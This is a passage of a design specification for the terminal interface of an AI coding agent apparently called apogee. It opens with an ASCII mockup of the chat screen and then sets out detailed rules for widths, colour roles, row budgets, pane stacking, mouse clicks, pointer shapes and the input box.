▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
❯ The last prompt that the user sent is in white text. It's background color should be
  dark gray. Word wrap must apply everywhere, and it breaks short of the right edge:
  one column stays free between the text and the scroll bar, two between the text
  and the window edge while no bar is painted. The user must be able to scroll up in
  the chat session to see the complete chat history. The session area follows the
  generated output: while the view sits at the bottom, every repaint keeps the tail
  visible as it streams. A sent prompt is simply appended at the tail of the history
  already on screen — nothing is padded below it, so the session never jumps to open
  the new prompt alone at the top of an emptied area with the history out of sight.
  A prompt reaches the top row only naturally, once the answer beneath it has outgrown
  the visible area; from there it is overlaid on the top row as a sticky header while
  its replies are on screen. Scrolling up detaches from that: the view holds exactly
  where it was scrolled to and new output no longer moves it. Scrolling back down to
  the very bottom — or sending a prompt — resumes following (this is also implemented
  in apogee-code). Every repaint the frame owes is a consequence of a change of state,
  never a step a handler remembers: a handler mutates, and the update's tail lays the
  frame out and repaints it — a handler lays out itself only when it reads the geometry
  straight afterwards, and says so.
  The block is padded by half a row at each end: a row of `▄` above its first line and
  a row of `▀` below its last, drawn in the block's own gray as the glyph's colour on
  the terminal's own background, so the gray field reads half a row taller at the top
  and at the bottom. That holds for every sent block — a submitted `❯` prompt, a
  delivered `⧖` interjection and a run view's task row alike. The pad rows stand where
  the blank separator would: a half row stands in for the empty line above or below the
  block wherever one exists, and is added where none does — at the transcript's top and
  its bottom, under a run view's header, and at the seam between two adjacent padded
  blocks, where the upper block's `▀` stands in for the one separator and the lower
  block's `▄` is added. They are paint, not text: a copy leaves them out, so the
  clipboard holds what the unpadded transcript would — a half row standing in for a
  separator copies as that empty line, an added one as nothing — and a drag paints no
  selection shading on them; the block cursor steps past them to the block's first row
  with words on it. A terminal with no colour to paint the half in (`colorprofile.Ascii`,
  `colorprofile.NoTTY`) gets the flat block with its blank separators back instead.
▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀
✦ The LLM's answer looks like this. Between the user's prompt and the agent's response
  the prompt block's `▀` half row stands in for the one empty line — and there is
  exactly one empty line between the answer and the next block, never two or three:
  the answer's own leading and trailing blank lines are trimmed off. Below there is
  the layout of a tool call.

✦ Read 1 file ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ ▼
✦ Read
  ┕ main.go ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ 154 lines

✦ Read 3 files ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ ▼
  ┕ Read (3) ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ 570 lines ▶

✦ Ran 1 command ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ ▼
✦ Terminal
  ┕ go test ./... ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ exit 0 · +3 more lines ▶

✦ Diff Preview ×1 ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ ▼
✦ Diff Preview
  ┕ main.go ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ +2 −2 ▼
    1 - a code line that has been removed
    2 - another code line that has been removed
    1 + a new code line
    2 + another new code line
                                                                            see less…

✦ Sub-agents (1) ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ ▼
  ┕ survey the tests ✓ ⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯⋯ 2 tool calls · 12k/32k · Found 4 gaps ▶

✦ This is the last message from the LLM. There must always be one empty line between
  chat content and the bottom prompt/information section like displayed here.

▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔ centered session name ▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔▔
  ⠉⠹ reading · 3s [total 01:04s]                               16k/32k 50% █████░░░░░
╭─────────────────────────────────────────────────────────────────────────────────────╮
│ Send a message…  ⏎ send · ⌥⏎ newline · ↑ recall · ⌃c quit                           │
│ This text box can be multiline. The text edit area auto increases height to         │
│ accomodate the bigger message. Clicking into this field should position the cursor  │
│ at the clicked position. The background color of this box is black. The border      │
│ of this prompt box are dark gray.                                                   │
╰─────────────────────────────────────────────────────────────────────────────────────╯
  workstation ✦ qwen3.6-27B-Q4_K_S.gguf ✦ high                           ◐ ask before
  ~/Repos/apogee
▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁▁

---

## What "width" means everywhere below

**Every width in this document is the width the terminal actually paints.** "How many columns
does this string occupy" has two answers and they disagree: the grapheme-cluster measure counts
`⚠️` (an emoji carrying VARIATION SELECTOR-16) as two cells, the older wcwidth measure counts it
as one, and which of the two a terminal paints in is a capability it either announces at start-up
(mode 2027, "Unicode core") or never mentions. Apogee measures in whichever one its own painter
is using — the TUI's single **width authority**, which starts at wcwidth and follows the painter
to the grapheme measure the moment the terminal says so
([ADR 0030](.capcom/knowledge/decisions/adr-0030.md),
`internal/tui/width.go`). So every rule below that says *width*, *column*, *wraps at* or *is
padded to* is stated in cells the terminal really shows — never in cells a library computed off
to one side.

**The prompt box is the one exception, on purpose.** The caret mirrors and the box's own height
mirror a third-party widget's internal wrap, and a mirror's oracle is the widget: they measure
the way that widget measures, whatever the painter chose. That is what makes the caret land under
the glyph the pointer is on.

---

## What "colour" means everywhere below

**Every colour in this document is a role, and the hex beside it is one scheme's answer.** Colours
come from the active **colour scheme**: one YAML file of 30 semantic roles, selected by
`ui.color-scheme`, shipped as `dark` and `light` and overridable per user from
`~/.apogee/schemes/` ([ADR 0040](.capcom/knowledge/decisions/adr-0040.md),
the glossary's **Color scheme**, `capcom know show color-scheme`). Every hex quoted below is the built-in **`dark`** scheme's value — what
apogee paints until someone picks another — and is named with the role key that carries it, so a
scheme swap moves all of them at once, live, with the screen repainted from scratch.

**What a scheme cannot do is change any shape in this document.** It recolours only what apogee
already colours: no full-screen background is painted, so the terminal's own background stays the
field the transcript is drawn on, and no glyph, marker, width or row budget is themed. The bottom
chrome is one band: the hairlines, the status line (the gauge's filled cells included), the input
box and both footer rows each paint `surface` explicitly to the full width, while the gap row above
the `▔` hairline stays on the terminal's own background with the transcript. A painted field's
cells at a row's edge — the bottom chrome, a sent prompt block, the breadcrumb, a popup, the staged
band — are written as characters, never left to a terminal erase: a terminal that erases in its own
background (Terminal.app) would otherwise show that background through the field's tail. Only the gauge's empty track keeps its `chrome` groove (ADR 0040, amended 2026-11-05). Two roles
are load-bearing rather than decorative and every shipped scheme is tested for them: `skill` and
`file-ref` must stay tellable apart (ADR 0027), as must the four `mode-*` tones — and the footer's
git tones, `warning` and `success`, must stay apart from those four and from `error`, and so must
the footer's model accent, `footer-accent`.

**The footer is coloured by meaning, and the user may recolour its facts — never its state.** By
default every footer segment wears `muted` except where a colour says something: a non-zero `Δ` or
`↓` git count in `warning`, a non-zero `↑` in `success`, a zero count muted, and the model in its
`footer-accent` tint. Nothing else changes tone by default. `ui.footer.colors` overrides a segment's
colour with a scheme **role name** — `host`, `model`, `effort`, `workdir`, `branch` or `spend`, each
mapped to a role such as `success` — so an override is still a role, resolved in whatever scheme is
active and moving with a scheme switch; a raw colour is not accepted. `branch` recolours the git
segment's branch alone; its counts keep their meaning's tones. The **mode marker stays the loudest
thing on the footer**: it and the offline marker carry the session's state, take no override, and
keep their `mode-*` tones and the offline marker's own (`error` for `offline`, `warning` for
`loading`). A watch's `watching` marker is state too, and so is the
watched workdir it leads ("While you watch", below): both wear `footer-accent`, and a `workdir`
override recolours neither. An unknown segment, `mode`, `offline` or an unknown role is
refused at load, naming the key and the value — the role set is compiled in, so unlike a scheme
file's unknown role it is never forgiven (ADR 0040 decision 8, amended 2026-11-05). An override
changes colour only: no segment's text, width or place moves with it.

**The glyphs this document draws are the default set.** `ui.glyphs: safe` swaps them, cell for cell
at the same width, for shapes nearly every terminal font carries (`♦` for `✦`, `›` for `❯`, a `·`
leader for `⋯`, an ASCII spinner) — the full list is in `docs/manual/configuration.md` (`ui.glyphs`).

---

## What "height" means: one row budget, and the transcript pays it

**Every pane above the input box takes its rows from the transcript.** The approval and ask
prompts, the `/sessions` browser, the `/model` | `/server` picker, the `/settings` pane, the
`/usage` report, the `/inspect` wire-traffic pane, the `/thinking` pane, the `/advice` pane, the `/mcp` pane, the `/` and
`@` dropdown, the staged-interjection band and the skill-suggestion row all sit in the frame between the session area and the bottom chrome,
and the session area is what shrinks to seat them. The frame is composed from ONE derivation of
how many rows are left over, so the rows the transcript is drawn on, the rows a mouse click may
address in it, and the rows an overlay paints are the same three answers to one question — a click
on a pane's border or on a session row selects nothing in the transcript, because there is no
transcript there. **And the wheel follows the pointer:** a notch over any open pane scrolls THAT
pane — its rows are not the transcript's — and the transcript is what a notch reaches everywhere
else, the approval and ask prompts included, since those two leave the transcript scrollable under
them and claim only the notches inside their own box. The input box claims its own notches the
same way, but only while its draft overflows: then a notch over it scrolls the draft instead (see
"A capped box is a window onto the draft").

**And the click follows the notch.** Every boxed pane the wheel routes to answers a click off the
same rectangle and the same rows. On the five that ask a question — the approval prompt, the ask
prompt, the `/sessions` browser, the `/model` | `/server` picker and the `/` | `@` dropdown — a
click on a row moves the highlight onto it, the way `↑`/`↓` do (ticking its box where the question
is multi-select, exactly as `␣` does), and a **second** click on that same row is the `⏎` the
highlight was already offering: it takes the approval decision, sends the answer, loads the session,
switches the model, completes the token in the box. The first click leaves the rows where they stand
rather than re-centring the list on the row it highlighted, so the second click, at the same spot,
lands on that same row; a key or a notch re-centres the list as it always has. It is always two clicks, never select-and-send
in one: the row an activating click may take is the row the *pointer* highlighted, so a pane's own
opening highlight — `Allow` on the approval prompt, `/clear` at the top of the `/` menu — can never
be turned into an answer nobody gave. The approval prompt's arming delay gates that second click
exactly as it gates `⏎` — and so does the same delay on the ask prompt, the adoption pane and the
two start-up offers, which share it — and a click on an ask pane's choice is swallowed while the input box holds
a typed answer, the same guard the arrows take there. A click inside the box but on no row — the
title, a blank, the hint, the border — belongs to the pane and does nothing. (The `/settings` pane
is the one that is not answering a question: a click there selects a key row outright, as it always
has, and `⏎` is still what opens the value.)

**What a click OUTSIDE a box means is one rule for the whole frame**, and no version of it ever
cancels a question, dismisses a pane where `esc` would cancel the Turn, cancels the Turn, or stops a
sub-agent's run: those meanings are `esc`'s and `^x`'s, and a stray of the pointer never carries them. What is left is whether the pane closes
and whether the click is spent on closing it:

| Pane | A click outside it |
| --- | --- |
| `/usage`, `/inspect`, `/thinking`, `/advice`, `/mcp` | dismisses the pane, and the click still lands where it was aimed |
| `/sessions` browser, `/model` \| `/server` picker | dismisses the pane, and the click is spent on that — these two are modal |
| `/workflows` view | dismisses the pane, and the click is spent on that — it is modal; while a recipe is being named (the `^s` name row is up) every click, inside the box or out, is claimed and ignored, and the pane and the name typed so far stay |
| `/` \| `@` dropdown | dismisses the menu, and the click still lands where it was aimed — the menu decides nothing, and the next keystroke re-derives it |
| approval prompt, ask prompt | leaves the question standing and is not the pane's at all: it seats the caret and starts a transcript drag exactly as it would with no prompt up, and on the footer it meets the controls' own gates (below, "The footer's click gates"): the mode marker opens nothing while a decision is pending, the git segment notes that git actions wait for the Turn to end, the model segment that switching model waits until apogee is idle and the host segment that switching server waits until apogee is idle |

The last row is why the two decision panes are *soft*-modal to the pointer as they already are to
the wheel: the prompt stays live under an ask question, and a pane that swallowed every outside
click would take the caret seat and the transcript drag away for as long as its box was up. Each row
of this table is one pane's own answer, stated once on that pane's row of the pane table
(`internal/tui/panes.go`) beside its key claim and its wheel; the order the frame asks the panes in
is a separate list, and never the table's.

**And the pointer shows what a click does — where the terminal can say so.** With
`ui.pointer-shapes` on, the mouse pointer takes one of three shapes where it rests, each the answer
to "what would a click here do?", asked of the same hit test the click itself acts on, in the click
chain's own order — so the pointer never promises a click the frame would refuse:

| Under the pointer | Shape |
| --- | --- |
| the input box's text rows while the box is editable; the open `/settings` field's text | `text` (I-beam) |
| a row a pane's click acts on — a `/settings` key, a session, a picker or `/workflows` row, an approval or ask choice, a `/` \| `@` entry; the footer's mode marker, its git segment, its model segment and its host segment, wherever the footer's click gates let a click there act; a transcript block that hides something, anywhere on it | `pointer` (hand) |
| any other transcript line — it is drag-selectable | `text` (I-beam) |
| a pane's chrome and prose, the inside of a report, the outside of a modal list (where a click only dismisses it), and everywhere else, the transcript's rows past its content included | `default` (arrow) |

Outside its box a pane answers only where its click claims: the decision prompts, `/settings`, the
reports and the dropdown leave the point to what lies under it, exactly as the outside-click table
above leaves the click. **The gate.** The shapes ride OSC 22 (kitty's pointer-shapes protocol,
`OSC 22 ; <name> ST`), and apogee writes them only while the setting is on AND this terminal
answered the in-session query `OSC 22 ; ?default,text,pointer ST` with `1,1,1` ahead of the DA1
request sent right behind it as a sentinel ([ADR 0106](.capcom/knowledge/decisions/adr-0106.md)).
A DA1 reply arriving first, any other answer, or no answer at all keeps the feature off, and no
timer stands in for the answer — a slow or silent terminal simply stays off. The query is sent only
while the setting is on — at start-up, or when `/settings` turns it on — and one answer is kept per
session. Under **tmux** the query and the shapes are written raw, never wrapped in tmux's
passthrough, so tmux leaves the query unanswered and the feature stays off there. **While the gate
is shut apogee writes no OSC 22 byte and keeps cell-motion tracking (mode 1002)**: a button-less
motion — a hover — is never reported, so a terminal that cannot show a shape pays no motion traffic.
Only while it is open does apogee ask for all-motion tracking (mode 1003), and a hover writes a
shape only when it differs from the last one written; a drag keeps the shape it started on, since a
held button reports its own motion. The mouse re-assert after a tool child says the last shape
again. **And the pointer is handed back.** Whenever apogee lets go of the terminal — its exit, on
both the main and the alternate screen's pointer stacks, and the handoff to `$EDITOR` from
`/settings` — and when the setting turns off, it writes the empty-name reset `OSC 22 ; ST`, and only
when a shape was ever written, so a session that never showed one writes no reset either. It is
purely visual: nothing about the pointer reaches the model.

**And a pane in that slot sits flush on the bottom chrome.** The frame spends exactly one blank gap
row, and it sits ABOVE the slot — between the session area and whatever comes next — so the approval
and ask prompts, the `/sessions` browser and the `/model` | `/server` picker each seat their bottom
border directly on the `▔` hairline, with no empty row painted against it. That is how the `/` and
`@` dropdown and the staged-interjection band already hug the input box from below, and the panes
above the hairline now read the same way rather than each carrying a spacer the others did not. With
no pane open nothing moves: the gap row still lands directly above the `▔`, exactly where it always
did. Which side of the slot the row falls on is a stacking question and not a budget one — the frame
spends the one row in every composition — so none of the arithmetic below knows about it. The blank
a pane keeps above its key legend (below) is not a counter-example: that row is INSIDE the box,
between the pane's rows and its hint, and the bottom border still seats on the `▔` with nothing
between the two.

**A short window shrinks the panes rather than pushing the box off-screen.** A pane never promises
rows the frame cannot hold: it spends what the window can spare above the input box, so a long
choice set on a half-height pane scrolls a smaller window around the selection, and on a window
too short for both, the pane keeps its rows and the session area goes to nothing. The input box
and the footer are never the ones that give way — they are the frame's floor. (The box's floor is
the box, not every row a draft grew it to: see the decision-surface rule below.)

**The budget is the FRAME's, not each surface's.** All of them are spending the same rows, so they
are allotted them together, once, before any of them is drawn — never each against the whole window
as though it were the only thing in it. A budget sized that way is exactly right one surface at a
time and wrong the moment two are open: a `/` menu typed while messages are queued asked for its
rows and the band asked for its six, and the frame that came out was four rows past the terminal's
last one, with the input box and the footer off the alternate screen. Which is a thing the human
does on purpose — the band is up because they are typing while the agent works, and the dropdown is
up because they are typing.

**So the surfaces give way in a fixed order, and the order is a claim about what the human is
doing.** The **session area** goes first and goes to nothing; then the **skill-suggestion row**,
which is advice about a message that has not been sent yet; then the **staged band**, which is a
reminder rather than a control, and whose count the status line is carrying anyway; then the
**`/` and `@` dropdown**, which a keystroke opened and a keystroke dismisses; then the
**`/mcp` pane**, a reading of the MCP fold, which keeps every server's state whether or not the pane
is drawn, and a status a reader asks after rather than a stream they sit and watch; then the
**`/advice` pane**, a window onto a board that keeps every advise firing whether or not the pane is
drawn, and a record of what the model was told rather than of what it is thinking now; then the
**`/thinking` pane**, a window onto a board that keeps every turn's reasoning whether or not the
pane is drawn, and prose a reader comes back to rather than the evidence of a call that has just
gone wrong; then the **`/inspect` wire-traffic pane**, a window onto a ring that keeps its records whether or not the
pane is drawn — reopened on a taller window it says exactly what it would have said; then the
**`/usage` report**, a question already answered; then the
**`/settings` pane**; then the **`/sessions` browser and the picker**; and last the **approval or ask
prompt**, which the run itself is blocked on. The footer is not in the division at all, and the input box is in it only at
its very end, and only for the prompt (below). Two panes can want the same rows, and on a window
that cannot seat both, the one further down that order is not drawn.

**A decision surface is never invisible while its keys are live.** The approval and ask prompts are
the two, and being last in the give-way order is not enough on its own, because the **input box**
was outside the order entirely: a three-line draft grew the box by two rows, the frame had four to
give above it, and the prompt fell off the allocation with `a`/`d`/`s` still answering it — the
whole of what the frame then said about the decision being `approval needed` on the status line, no
tool name. So the box's **extra draft rows** join the order, at the very end of it: the box always
keeps one content row, and the rows a draft grew it past that give way to the prompt — and, past
the order entirely, to the frame itself (below). "The input box never gives way" is about the box,
not about every row a draft grew it to —
the box is on the frame at every window size, and what the human was typing is still in it, drawn
on as many rows as the frame can pay for. The dropdown, the browser and the picker never take the
box's rows: the browser and the picker own the keyboard while they are open, so no draft can be
growing beside them, and the dropdown is a completion of the very draft it would be shrinking.
Below thirteen rows there is no pane at all (twelve under a one-row footer; see the four-row floor
below), which is the floor of the pane arrangement rather than an exception to this rule; the frame
has a lower floor of its own, and it is the last thing this section states.

**The box's extra rows give way to the FRAME as well, which is not a place in the order at all.**
The order above divides the rows the window can spare; the frame bound is about the window itself.
Every row a draft grows the box is a row taken out of the same window everything else is spending,
so past a point the box alone — no pane, no queue, nothing open — composes a frame past the
terminal's last line, and it did: a six-line message on a 12-row terminal put the footer two rows
off the screen, and a ten-line one did it to every terminal under eighteen rows. So the box is
capped at whatever leaves the frame inside the terminal, whether or not a prompt is up: five rows
on a 12-row terminal, one row on an 8-row one. The session area is what pays for those rows,
exactly as it pays for a pane's — it is first in the order and it goes to nothing.

**The pending-image line gives way on the same terms as the draft's extra rows.** While an image is
attached for the next message, an `attached: <name> (<size>)` line sits directly above the box and
is paid for out of the box's rows. It is not part of the frame's floor, so where the floor leaves no
row for it — at nine rows and below, eight under a one-row footer — it is not drawn, and while the
approval or ask prompt is up it gives way to that pane's four rows too, so an attached image never
pushes the frame past the terminal or a decision surface off it. The images stay pending; only the
line that names them is not drawn, and it comes back with the rows. Once the images are sent the line goes, and the sent
block names them on a row of its own (see "A sent image is named in the block").

**A capped box is a window onto the draft, and it says how much of it is out of sight.** The box
scrolls to keep the line the caret is on in view, and the draft ITSELF is never cut: it is what the
human typed, not prose apogee derived, and it is the one kind of content in the frame that cannot
be recovered from anywhere else. What the box is not drawing is counted on the box's own **top
border**, in the same `… (+N more lines)` marker every pane uses and on the same narrow ladder
(`… +3` where the full phrase does not fit). The border is the row the box always owns and that
carries nothing else — the box's title row in every way that counts — so the count costs the draft
no row. It differs from a pane's title row in one place only, at the bottom of the width ladder: a
pane sheds its NAME to keep its number, and this row has no name to shed, so under the width even
`… +3` needs, it stays a plain border rather than drawing a clipped count. `… +1` of `… +19` is not
a quieter statement of the fact; it is a false one. While rows are out of sight the prompt box
also carries the scroll bar every overflowing pane does ("The scroll bar and the column it hangs
in"): each content row is the text, one blank column, the bar, the box's right pad and its border,
and the text gives up those two columns only while the draft overflows — a draft that fits draws
exactly the box it always did. `ui.show-scrollbar` gates this bar as it gates the others, and the
`+N` count stays on the top border, bar or no bar. **And the wheel scrolls the draft while it
overflows:** a notch with the pointer over the box, its borders included, moves the caret up or
down by the transcript's notch rows and the window follows it, so every notch moves the window and
its thumb until the draft's end is reached, the transcript left where it was. Over a box whose
draft fits — or one that is not taking input — the notch scrolls the transcript, as it does
everywhere else.

**The frame's own floor is nine rows, and below it the frame is its floor and nothing more.** With
the session area gone the frame is one blank gap row, the `▔` hairline, the status line, the input
box (its two borders and its one content row), the footer's rows and the `▁` hairline under them —
nine rows under the default two-row footer, every one of them something the rules above forbid
giving way. The floor counts the rows `ui.footer.rows` lays the footer out in: a one-row footer
makes it eight, and one row more for the session area at every height above it. At exactly nine the
frame is that chrome and it fits. **Below nine it does not fit, and what it does there is
deliberate:** it composes its floor and no more. A long draft, a queued message or an open pane
cannot make it grow past nine on an eight-row terminal any more than on a nine-row one, so the
overflow is bounded at one row per row the terminal is short and never compounds. Clipping the frame
to the window instead was considered and rejected: it would make "the frame never exceeds the
terminal" trivially true at every size, and the next real overflow would then arrive silently
instead of failing a test.

**A pane that gives way entirely leaves its fact on the status line.** That is the band's licence
for disappearing — the `N queued` readout carries the count — and the status line therefore owes
that readout the same width discipline a pane's title row owes its count (below): the left slot is
composed **to** the window rather than composed long and clipped to it, so a narrow window sheds
the activity phrase around the count and never the count off the end of the row. The Exchange total
and the quiet qualifier (below) are rungs lower still, given up in that order before the phrase
itself is trimmed: the total first, then the qualifier, each dropped whole rather than truncated.

**A surface still gets its irreducible rows before any other surface gets a comfortable one.** Each
open pane's four (below) come off the top of the budget, so a passive band can never squeeze out
the pane being acted on; the band then takes what it wants out of what is left, which is why it
costs the session area rather than the pane beside it; the session area keeps a three-row reserve
out of the remainder; and only the surplus past all three makes a pane taller than its floor, split
evenly when more than one is open.

**The smallest honest pane is four rows, and what those four buy is the pane's own business.**
Four is the floor for every pane alike, because the allocation cannot know which rows a pane is
about to draw — a floor one row generous seats a pane that then fills it, where a floor one row
short would seat one that cannot be drawn. What differs is the chrome each pane spends out of them.
The `/sessions` browser, the picker and the dropdown spend all four — two borders, a title row and a
key hint — so at the floor they show no rows AND no prose, rather than keeping one row back for
either; they still say what they are and how to act, which is the least a pane can be and still be
worth drawing. Four is a floor SHAPE rather than a pane's usual one: the blanks the rule below sets
around a pane's rows are already given up at that height, so a pane drawn in four rows is its chrome
and nothing else, and it wins those blanks back only once the window can pay for both of them and
still seat a row. The **approval prompt** spends two: its name rides the top border and it draws no
hint row at all, its shortcut letters being written beside the options they take, so the other two
rows are one line of body and one decision row. The **ask prompt** spends three — two borders and
its hint — and puts the fourth into the first line of the question, its name having gone into the
question itself; where the question is too long to be that one line, the row goes to the elision
marker and the question's lead moves up onto the border, which costs the pane nothing. What no pane
may do is claim a fifth row the frame has not got — and the blanks below are not that fifth row:
they are spent INSIDE the rows the pane was granted, booked out of its own window before its rows
are seated, which is exactly why they are the first thing it hands back. Under the nine
rows of fixed chrome below the session area, that puts the shortest terminal a pane can be drawn in
at all at **thirteen rows** (twelve under a one-row footer) — and at thirteen the session area is
already gone, so the frame is exactly the pane and the chrome together.

**Above that floor a pane breathes: one blank row over its row block, one under it.** A pane's rows
are a block rather than more of the prose above them — on a decision surface the body asks and the
rows answer — so a blank sets the block off from whatever stands over it and a second closes it off
from the key legend beneath. Both are house rules rather than one pane's taste, and both are the
BUILDER's to state: the painter draws the pads it is asked for and defaults neither, exactly as it
already does for the body's own pads (ADR 0053). Every boxed pane asks for the opening blank unless
the line above its block is already one — `/settings`, whose body closes on a blank — and asks for
the closing blank whenever it has a hint, which is why
the hintless approval prompt opens on a blank and closes on its border, and why a pane with no rows
at all still keeps the blank above its legend: a legend flush under prose reads as that prose's last
line rather than as the pane's footer. **The pair is booked out of the row window before the rows
are seated against what is left**, which is the only ordering under which an overflowing list
breathes too — spent afterwards the blanks would come out of the lines the seated window left over,
and a window that overflowed leaves none, so the pane with the most rows to read would have been the
one pane without the blanks that make them readable. **And they give way first, together.** Where
what remains cannot seat the anchor row, both pads are handed back to the rows at once — never one,
because half a pad moves the block instead of setting it off — and the pane is down to the floor
shape above. That is why the at-the-floor sketches in this document show no blanks at all. A list's
typed filter takes no part in the trade: it rides the pane's title row, so it costs no line of its
own and the blanks around the rows are the same with a filter as without one (ADR 0053, 2026-10-14
amendment rule 5).

**One pane may claim the whole budget: the full-height class.** Every pane above spends what the
window can *spare* — the session area keeps a three-row reserve, and only the surplus past it makes a
pane taller than its floor. `/settings` is the first pane for which that is the wrong division. It is
not a choice to scan beside a conversation but a **screen to read instead of one**: some thirty
configuration keys with their values, their section headers and their sources, which a scrolling
eight-row window turns into a keyhole. So while it is open the session area keeps **no reserve at
all** — the transcript gives way entirely, the way it already does on a short window, and every row
past the pane floors and the band's claim goes to the pane (ADR 0035). It takes those rows from the
**transcript** and never from a sibling: the even split of the surplus between open panes is
untouched, and in practice there is nothing to split with, because the verb is idle-only and the pane
swallows every keypress but the frame chords (`ctrl+c` and `ctrl+l`, which keep their frame meaning
under every pane) — no prompt, browser, picker or dropdown can be up beside it.

**Nothing else about a full-height pane is special, and that is the point.** Its irreducible height
is the same **four rows** every pane's is, spent the same way (two borders, a title row, a key hint);
below thirteen rows it is not drawn at all, exactly as no pane is; the input box, the footer and both
hairlines are the frame's floor here as everywhere; and a draft the human has grown takes its rows
out of the same budget, so a long draft shrinks the pane rather than the box. Above the floor it
spends the rows in the pane's own order: the **rows first**, its body block — the **description
header**, which names what the key under the `❯` is for — kept ahead of them by the same claim the
ask prompt's question makes, so the caption is the line the pane would otherwise hand back. That
header is a **fixed-height region**: a `Description:` lead, at most **two lines** of the description
itself whatever it measures, and one blank line closing it off from the list, so walking the list
with `↑/↓` moves the highlight and nothing else (ADR 0037). A longer description loses its tail to
an `…` on the second line rather than the list losing a row to it. And when the frame can seat it
nowhere, it does what every surface that disappears owes: it **leaves its fact on the status line**.
For this pane the fact carries the way OUT as well — `settings — esc close` — because it is swallowing every
keypress but the frame chords on a window that is showing none of it, and a frame that went quiet there would read as an
idle session with a dead keyboard.

**The value sub-list is the one state in which a full-height pane is short.** When `⏎` on an enum key
turns the pane into the second step of its edit — the list of values that key may take (ADR 0035), or
the entries of `servers:` on the row that moves the session (ADR 0037) — the pane paints that handful
of rows and the ones it does not use go back to the **transcript** for as long as the question is
open. That is the budget rule working as written rather than an exception to
it: the grant is the whole budget, and a pane spends the rows it *has*. It is also right for what the
state is — four answers to one question, all on the screen at once, which is the approval menu's shape
and not a screen to read.

**The pane's other replaced state is a field, and it spends the budget the list would.** `⏎` on the
inline system prompt turns the row list into the **multi-line editor** its prose is written in
(ADR 0037): the same border, the same title and the same description header — which is already about
the key being written, because it describes the selected row — with the value's own lines where the
rows were, every one of them in the edit tone so the block reads as one field. Two things separate it
